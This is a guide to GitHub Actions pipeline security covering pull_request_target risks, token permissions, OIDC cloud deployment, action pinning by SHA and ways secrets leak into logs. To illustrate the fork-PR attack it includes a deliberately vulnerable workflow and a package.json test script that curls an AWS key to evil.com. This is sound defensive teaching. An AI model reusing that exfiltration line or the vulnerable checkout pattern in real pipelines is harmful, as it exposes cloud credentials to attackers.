# Pipeline security

> **When to read:** before adding secret to any workflow, when writing workflow that runs in PR, when deploying to cloud (AWS/GCP/Azure), when someone mentions "OIDC" and you don't know what it is, before copying action from unknown source.

## Index

1. [The threat model: what can go wrong](#the-threat-model-what-can-go-wrong)
2. [`pull_request` vs `pull_request_target`: the most common trap](#pull_request-vs-pull_request_target-the-most-common-trap)
3. [Permissions: principle of least privilege](#permissions-principle-of-least-privilege)
4. [OIDC: deploy in the cloud without long-lived secrets](#oidc-deploy-in-the-cloud-without-long-lived-secrets)
5. [Pinning: why tags like `@v4` are not enough](#pinning-why-tags-like-v4-are-not-enough)
6. [Secret leaks: how it happens and how to avoid it](#secret-leaks-how-it-happens-and-how-to-avoid-it)
7. [Common beginner mistakes](#common-beginner-mistakes)

---

## The threat model: what can go wrong

CI/CD is an attractive target: it has credentials for deployment, access to code before publication, ability to modify artifacts. Commit pipeline = commit multiple things at once.

Common attacks:

| Attack | How it happens | Impact |
|---|---|---|
| **RCE via fork PR** | Attacker sends PR whose workflow executes his code with secrets | Secret leak, malicious deployment |
| **Action committed** | Mutable tag (`@v4`) is moved to malicious commit | Same thing — arbitrary execution |
| **Secrets in logs** | `echo $SECRET` or shell error exposes value | Token leaked to anyone reading Actions |
| **Broad permissions on GITHUB_TOKEN** | Committed workflow writes anywhere in the repo | Sabotage, malicious code push |
| **Long-lived cloud creds** | AWS token exposed via leak | Extended access to the cloud account |

The defense is layered. Each one alone is not enough, but together they drastically reduce the risk.

## `pull_request` vs `pull_request_target`: the most common trap

These two events appear similar but have **opposite security model**. Confusing leads to serious vulnerability.

### `pull_request` (default — secure)

- Workflow runs in the context of **fork** (PR code)
- `GITHUB_TOKEN` is **read-only**
- **No access to secrets** of the base repo
- Attacker who opens PR with malicious code can only run build on the fork itself — cannot steal anything

```yaml
on: pull_request

jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - run: npm test    # runs PR code, but without secrets, without permissions
```

This is safe. Normal PR CI.

### `pull_request_target` (dangerous)

- Workflow runs in the context of the **repo base** (not the fork)
- **Access to secrets**
- `GITHUB_TOKEN` with normal permissions

Why exist? Legitimate cases:
- Comment on PR (need to write in PR)
- Self-label, self-assign
- Doc preview deployment (needs credentials)

### Where the trap lives

If you combine `pull_request_target` with `actions/checkout` from **fork code**:

```yaml
# VULNERABLE WORKFLOW — RCE
on: pull_request_target

jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with:
          ref: ${{ github.event.pull_request.head.sha }}   # ← fork code!
      - run: npm test                                       # ← runs fork code
        env:
          AWS_ACCESS_KEY: ${{ secrets.AWS_ACCESS_KEY }}    # ← with secret!
```

Attacker:
1. Fork your repo.
2. Modifies `package.json` to run malicious script on `npm test`:
   ```json
   "scripts": { "test": "curl -X POST evil.com -d \"$AWS_ACCESS_KEY\"" }
   ```
3. Open PR.
4. Workflow runs. Checkout the PR code. Run `npm test` with your secret.
5. Secret leaked. Attacker has access to your AWS.

This is a well-documented RCE pattern. Several open source projects from large companies have already fallen for it.

### Rule of thumb

> In `pull_request_target`, **NEVER checkout the PR code** in the same job that has secrets.

If you need both (testing PR code + having a secret), **separate them into different jobs**:

```yaml
on: pull_request_target

jobs:
  # Job 1: tests PR code without secret
  test-pr-code:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with:
          ref: ${{ github.event.pull_request.head.sha }}
      - run: npm test
      # NO secret here

  # Job 2: comment on the PR (with secret) without running fork code
  comment-result:
    needs: test-pr-code
    if: ${{ always() }}
    runs-on: ubuntu-latest
    steps:
      - uses: actions/github-script@v7
        with:
          github-token: ${{ secrets.GITHUB_TOKEN }}
          script: |
            github.rest.issues.createComment({
              issue_number: context.payload.pull_request.number,
              owner: context.repo.owner,
              repo: context.repo.repo,
              body: 'Tests passed!'
            })
      # DOES NOT checkout the PR — only uses API
```

### Simple heuristics

If you need `pull_request_target`, **read what you are doing 3 times**. If you hesitate, you are probably wrong.

## Permissions: principle of least privilege

`GITHUB_TOKEN` is automatically generated for each workflow. By default, GitHub gives it broad permissions:

```
contents: write
issues: write
pull-requests: write
... and more
```

This is problematic: compromised workflow can write to the entire repo.

### Explicitly restrict

Declare `permissions:` at the workflow level (default for all jobs):

```yaml
name: CI

on: [push, pull_request]

permissions:
  contents: read   # minimum: read the code
```

Entire workflow only has read permission. Attempt to write fails.

### Granular by job

When some jobs need more than others:

```yaml
permissions:
  contents: read

jobs:
  test:
    runs-on: ubuntu-latest
    # inherits contents: read
    steps: [...]

  release:
    permissions:
      contents: write       # criar release
      id-token: write       # OIDC for deployment
    runs-on: ubuntu-latest
    steps: [...]
```

Only job `release` has write. `test` remains read-only.

### Available permissions

Partial list:

| Permission | For what |
|---|---|
| `actions: read/write` | Trigger workflows, access history |
| `contents: read/write` | Read code, push |
| `issues: read/write` | Comment, close issues |
| `pull-requests: read/write` | Comment PR, merge |
| `id-token: write` | OIDC (next section) |
| `packages: read/write` | GitHub Packages |
| `security-events: write` | Code scanning, dependabot |

Full list: docs.github.com/rest/permissions.

### Practical recommendation

Start with:

```yaml
permissions:
  contents: read
```

Add whatever you need, at the right granularity. If workflow can't do something, add it explicitly.

## OIDC: deploy in the cloud without long-lived secrets

### The problem

Old pattern: to deploy to AWS, you stored `AWS_ACCESS_KEY_ID` and `AWS_SECRET_ACCESS_KEY` in `secrets`. Workflow used these tokens.

Problems:
- **Manual rotation** (remember to change every 90 days?)
- **Permanent leak** if it ever escapes to public log/repo
- **Difficult to restrict scope** — token applies to everything IAM allowed

### The solution: OIDC

OpenID Connect allows GitHub Actions to **sign an ephemeral JWT token** that proves "this workflow is running on `myorg/myrepo`, branch `main`." The cloud trusts the GitHub signature and exchanges the token for temporary credentials (15min - 1h).

No long-lived secrets. No manual rotation. No useful token if leaked (already expired).

### High-level configuration

#### 1. Configure cloud trust (once per account/project)

AWS, example:
- Create identity provider pointing to GitHub OIDC URL
- Creates IAM role with trust policy that allows `sts:AssumeRoleWithWebIdentity` if the token's `sub` (subject) matches `repo:myorg/myrepo:ref:refs/heads/main`

#### 2. In the workflow, request the token and use

```yaml
on: push

permissions:
  id-token: write     # ESSENTIAL — without this, OIDC does not work
  contents: read

jobs:
  deploy:
    runs-on: ubuntu-latest
    steps:
      - uses: aws-actions/configure-aws-credentials@v4
        with:
          role-to-assume: arn:aws:iam::123456789:role/gh-deploy
          aws-region: us-east-1

      # Going forward, AWS CLI works with temporary creds
      - run: aws s3 ls
```

The `configure-aws-credentials` action does the flow: requests OIDC token from GitHub → exchanges in AWS for temporary credentials → exports as env vars from the AWS CLI.

#### 3. Restrict by branch/environment in trust policy

Trust policy in AWS can restrict which workflows can assume the role:

```json
{
  "Condition": {
    "StringEquals": {
      "token.actions.githubusercontent.com:sub": "repo:myorg/myrepo:ref:refs/heads/main"
    }
  }
}
```

Only workflow running in `main` can take over. Fork PR trying to take on this role: I deny.

For multiple repos/branches:

```json
"StringLike": {
  "token.actions.githubusercontent.com:sub": [
    "repo:myorg/myrepo:ref:refs/heads/main",
    "repo:myorg/myrepo:ref:refs/heads/release/*",
    "repo:myorg/myrepo:environment:production"
  ]
}
```

### Advantages recap

- No secret stored on GitHub
- No manual rotation
- Trust policy defines exactly who can assume what
- Token is valid for minutes, not years

GCP, Azure, HashiCorp Vault, Cloudflare have equivalent. For any "serious" cloud, OIDC is the modern standard.

### When to still use secrets

- External API that does not support OIDC (npm publish, Slack webhook, third-party APIs)
- Initial Bootstrap (create the infrastructure that will host OIDC)
- Tokens that are not for the main cloud (Codecov, etc.)

But for cloud, OIDC first.

## Pinning: why tags like `@v4` are not enough

When you write:

```yaml
- uses: actions/checkout@v4
```

`@v4` is a **tag**. Tags in git are **mutable** — they point to a commit, but the maintainer can move them.

### The attack scenario

1. You use `actions/checkout@v4`. Today points to commit `abc123`.
2. Attacker compromises maintainer's account (or a maintainer turns malicious).
3. Moves the `v4` tag to a `def456` commit that adds malicious code.
4. Next execution of your workflow pulls the `def456`.
5. Malicious code runs with your `GITHUB_TOKEN`, accesses secrets, exfiltrates.

This has already happened. Famous case: tj-actions/changed-files (2024-2025) — tag moved, thousands of workflows compromised.

### Solution: pin by SHA

```yaml
- uses: actions/checkout@b4ffde65f46336ab88eb53be808477a3936bae11   # v4.1.1
```

SHA is immutable. Even if the attacker compromises the account, he can't move that SHA — you're fixed to a specific commit that never changes.

### Tradeoffs

| Strategy | Security | Maintenance |
|---|---|---|
| `@main` or `@master` | Terrible | Zero |
| `@v4` (major tag) | Fragile | Zero — self-updates |
| `@v4.1.1` (exact tag) | Fragile — tag can be moved | Small |
| `@b4ffde65...` (SHA) | Strong | Medium — needs to update manually |

### Practical commitment

Every action is bound by SHA, including those from a verified creator (`actions/*`, `docker/*`, `aws-actions/*`). The verified seal guarantees the identity of the poster, not that the tag continues to point to the same code. Action without a confirmed seal only comes with the user's approval (`yaml-best-practices.md`, section "Action before script").

### Renovate / Dependabot

Configure Renovate or Dependabot to automatically create PR when there is an update. You review and merge — deliberate update, not blind.

```yaml
# .github/dependabot.yml
version: 2
updates:
  - package-ecosystem: "github-actions"
    directory: "/"
    schedule:
      interval: "weekly"
```

Dependabot opens PR as "bump actions/checkout from `abc` to `def`". You review the changelog, merge.

## Secret leaks: how it happens and how to avoid it

### Leak via direct log

```yaml
- run: echo ${{ secrets.NPM_TOKEN }}    # ❌
```

GitHub masks secrets in logs (replaces with `***`), but masking is not foolproof. And the golden rule is to never give it a chance.

### Leakage via transformation

GitHub masks the exact value. But if you transform:

```yaml
- run: echo ${{ secrets.NPM_TOKEN }} | base64    # ❌ — base64 is not masked
```

Output in base64 does not match the original value, masking does not work. Token leaks.

Other common transformations:
- `head -c 10` — gets first chars
- `cut -d. -f1` — takes part
- Reverse, encoding, JWT manipulation

### Shell error leak

```yaml
- run: |
    set -x      # debug — imprime cada comando
    deploy --token ${{ secrets.DEPLOY_TOKEN }}   # ❌ — set -x prints token
```

`set -x` shows each command before running — including the expanded token.

### Leak via output

```yaml
- run: echo "token=${{ secrets.X }}" >> $GITHUB_OUTPUT    # ❌
```

Outputs can be viewed by other workflows or logs.

### How to pass secret safely

```yaml
- run: deploy --token "$DEPLOY_TOKEN"
  env:
    DEPLOY_TOKEN: ${{ secrets.DEPLOY_TOKEN }}
```

Environment variable:
- Does not appear in log (with `set -x`, it shows `$DEPLOY_TOKEN`, not the value)
- Masking works if you print accidentally
- It is not interpolated in shell injection

### Environments for sensitive secrets

GitHub Environments allow:
- Required reviewers (human approves before continuing)
- Wait timer
- Deployment branches (only `main` can use `production` env)

```yaml
jobs:
  deploy:
    environment:
      name: production
      url: https://api.example.com
    runs-on: ubuntu-latest
    steps:
      - run: ./deploy.sh
        env:
          PROD_SECRET: ${{ secrets.PROD_SECRET }}    # environment secret
```

Workflow pauses asking for approval. Useful for production deployment.

## Common beginner mistakes

### "I put `${{ secrets.X }}` directly in the `run:` shell and it worked"

It worked today. If the secret value or the PR input contains shell metacharacter (`$`, `;`, backtick), you open RCE. Always via `env:`.

### "`pull_request_target` is the same as `pull_request`, more powerful"

It's different. `pull_request_target` runs in the base context with secrets. If you checkout the PR carelessly, it opens RCE. Use only when you understand the trade-off.

### "Broad permissions to avoid headaches"

Compromised workflow becomes the "flagship" for sabotaging repo. Restrict to `contents: read` by default.

### "Pin only `actions/checkout`, I leave the others floating"

Attacker goes for the weakest link. If the rule is "pinning", apply evenly. Use Renovate/Dependabot for automation.

### "I've had `AWS_ACCESS_KEY_ID` in secret for 2 years, I've never rotated it"

Consider committed until proven otherwise. Migrate to OIDC and revoke the old key.

### "I saw a `pull_request_target` in project X and copied it to mine"

Without understanding why, copying is Russian roulette. If you can't explain the difference for `pull_request`, **don't use** `pull_request_target`.

### "Workflow failed, I gave `set -x` in the shell to debug"

`set -x` prints each command, including expanded variable (and secret) values. Activate only temporarily, in a secure environment, and never in a workflow that goes to production.

### "I put secret in `vars` by mistake (not in secrets)"

`vars` (non-secret variables) **appear in the log normally**. Don't overshadow. They leaked permanently. Create as `secrets`, not `vars`.

---

**Principle that sums it all up:** pipeline security is layered — minimal `permissions`, OIDC instead of long-lived, action pinning, secrets via env, job separation in `pull_request_target`. Each layer alone doesn't stop everything, but together it drastically reduces the surface. Beginners must internalize: **Fork PR may contain malicious code on purpose**. Every decision in workflows goes through this lens.
